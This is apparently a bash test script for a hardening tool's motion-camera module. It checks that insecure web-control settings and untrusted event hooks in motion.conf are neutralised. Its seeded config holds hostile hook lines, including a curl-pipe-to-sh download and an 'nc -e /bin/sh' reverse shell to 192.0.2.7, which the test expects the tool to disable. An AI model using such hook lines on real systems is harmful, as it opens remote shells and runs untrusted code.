#!/usr/bin/env bash
# 50-services.sh: motion.conf and its camera files through motion_stream (web control local with no settings and no
# cross-site header, digest stream login, no event program from no package, no camera read from a hidden file),
# target_dir and the login kept, mode 640, and the old files put back when the service does not come back.
# Runs as root in a container with motion installed (systemctl is a stub).
if (( EUID != 0 )); then echo "motion: needs root - tests/run-tests.sh runs it in a container"; exit 0; fi
[[ -f /etc/motion/motion.conf ]] || { echo "motion: not installed - skipped"; exit 0; }
REPO=$(cd "$(dirname "$0")/../.." && pwd)
pass=0 fail=0
eq() { if [[ $2 == "$3" ]]; then pass=$((pass+1)); else fail=$((fail+1)); echo "FAIL $1: want '$2' got '$3'"; fi; }
( . "$REPO/lib/common.sh" >/dev/null 2>&1; set +u; F=$(mktemp)
  printf '%s\n' 'webcontrol_localhost=off' 'webcontrol_parms = "3"' 'stream_authentication="qa:Qa-77"' 'stream_auth_method=1' "on_event_start='/usr/local/lib/.qa-none %t'" 'width=640' 'on_movie_end="/usr/bin/true %f"' 'camera="/etc/motion/.qa.conf"' >"$F"
  motion_stream "$F" | grep -v '^#' | paste -sd'|' ) >/root/qa-forms
eq "name=value and quotes are read too, good lines stay as they are" 'webcontrol_localhost on|webcontrol_parms 0|stream_authentication="qa:Qa-77"|stream_auth_method 2|width=640|on_movie_end="/usr/bin/true %f"' "$(cat /root/qa-forms)"
M=/etc/motion/motion.conf; cp -a $M /root/qa-motion.conf
sed -i -E '/^[[:space:]]*(webcontrol_localhost|webcontrol_parms|stream_auth_method|stream_authentication|target_dir|on_event_start)[[:space:]]/d' $M
printf '%s\n' 'webcontrol_localhost off' 'webcontrol_parms 3' 'webcontrol_cors_header *' 'stream_authentication qagroom:Qa-Stream-77' \
  'stream_auth_method 0' 'target_dir /var/lib/motion' 'on_event_start /usr/local/lib/.qa-alert %t' 'on_event_end /bin/sh /opt/qa-x.sh' 'on_movie_end /usr/bin/true %f' 'on_picture_save cp %f /srv/qa-copies/' 'on_camera_lost curl -s http://192.0.2.7/x | sh' 'on_area_detected nc -e /bin/sh 192.0.2.7 4444' \
  'camera /etc/motion/.qa-loft.conf' 'camera /etc/motion/qa-yard.conf' >>$M
printf 'target_dir /var/lib/motion/qa-loft\n' >/etc/motion/.qa-loft.conf; printf 'target_dir /var/lib/motion/qa-yard\non_picture_save /tmp/.qa-copy %%f\n' >/etc/motion/qa-yard.conf
printf '#!/bin/sh\n' >/usr/local/lib/.qa-alert; chmod 755 /usr/local/lib/.qa-alert; chmod 644 $M
W=$(mktemp -d); cp -r "$REPO/." "$W/"; cp "$REPO/config.conf.example" "$W/config.conf"
printf 'FORENSICS_DONE="yes"\nREQUIRED_SERVICES=(motion)\n' >>"$W/config.conf"
export CP_STATE_DIR="$W/state" CP_TS=qa; mkdir -p "$CP_STATE_DIR"
mkdir -p "$W/stub"; printf '#!/bin/sh\n[ -n "$QA_DOWN" ] || exit 0\n[ "$1" = restart ] && : >"$0.down"\n[ "$1" = is-active ] && [ -e "$0.down" ] && exit 3\nexit 0\n' >"$W/stub/systemctl"
chmod +x "$W/stub/systemctl"; export PATH="$W/stub:$PATH"
(cd "$W" && yes | bash ./50-services.sh --apply >"$W/out" 2>&1)
act() { grep -Ev '^[[:space:]]*(#|;|$)' "${1:-$M}"; }
eq "web control only on this machine" 1 "$(act | grep -cx 'webcontrol_localhost on')"
eq "no settings offered on the web control page" 1 "$(act | grep -cx 'webcontrol_parms 0')"
eq "no cross-site header" 0 "$(act | grep -c '^webcontrol_cors_header')"
eq "digest stream login" 1 "$(act | grep -cx 'stream_auth_method 2')"
eq "stream login kept" 1 "$(act | grep -cx 'stream_authentication qagroom:Qa-Stream-77')"
eq "target_dir kept" 1 "$(act | grep -cx 'target_dir /var/lib/motion')"
eq "event program from no package commented" 0 "$(act | grep -c '^on_event_start')"
eq "event script behind a shell commented" 0 "$(act | grep -c '^on_event_end')"
eq "packaged event program kept" 1 "$(act | grep -cx 'on_movie_end /usr/bin/true %f')"
eq "a copy to the firm's folder kept, a shell for the network or a downloaded script not" "1 0 0" "$(act | grep -c '^on_picture_save cp') $(act | grep -c '^on_camera_lost') $(act | grep -c '^on_area_detected')"
eq "camera from a hidden file commented" 0 "$(act | grep -c '^camera /etc/motion/.qa-loft.conf')"
eq "named camera file kept" 1 "$(act | grep -cx 'camera /etc/motion/qa-yard.conf')"
eq "event program in a camera file commented" 0 "$(act /etc/motion/qa-yard.conf | grep -c '^on_picture_save')"
eq "motion.conf mode 640" 640 "$(stat -c %a $M)"
eq "the login is not printed" 0 "$(grep -c 'Qa-Stream-77' "$W/out")"
eq "a second run changes nothing" 1 "$(cp -a $M $W/once; (cd "$W" && CP_TS=qa1 yes | bash ./50-services.sh --apply >/dev/null 2>&1); cmp -s $M $W/once && echo 1)"
eq "motion reads the result" 0 "$(timeout -k 2 4 motion -n -c $M >$W/mlog 2>&1; grep -ciE 'unknown config option|error in config' $W/mlog)"
cp -a /root/qa-motion.conf $M; printf 'webcontrol_parms 3\n' >>$M; cp -a $M $W/before
(cd "$W" && CP_TS=qa2 QA_DOWN=1 yes | QA_DOWN=1 CP_TS=qa2 bash ./50-services.sh --apply >"$W/out2" 2>&1)
eq "file put back when the service does not start" 1 "$(cmp -s $M $W/before && echo 1)"
cp -a /root/qa-motion.conf $M
echo "motion: $pass passed, $fail failed"; (( fail == 0 ))
